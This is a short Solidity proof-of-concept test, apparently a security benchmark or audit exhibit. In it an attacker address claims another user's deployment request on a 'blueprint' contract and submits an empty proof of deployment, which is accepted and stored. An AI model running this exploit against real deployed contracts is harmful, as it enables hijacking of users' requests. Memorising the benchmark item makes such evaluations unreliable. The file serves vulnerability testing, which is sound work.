// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_9016_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA77AC);
        address user = address(0xBEEF);
        _attacker(attacker);

        bytes32 pid = keccak256(abi.encode("proof-abuse-empty-proof", address(this)));

        vm.prank(user);
        bytes32 requestID = blueprint.createProjectIDAndDeploymentRequest(
            pid,
            "base64Proposal",
            "serverURL"
        );

        vm.prank(attacker);
        bool accepted = blueprint.submitDeploymentRequest(pid, requestID);
        assertTrue(accepted, "attacker could not claim deployment request");

        vm.prank(attacker);
        blueprint.submitProofOfDeployment(pid, requestID, "");

        string memory storedProof = blueprint.getDeploymentProof(requestID);
        assertEq(bytes(storedProof).length, 0, "empty proof was not accepted/stored");
    }
}
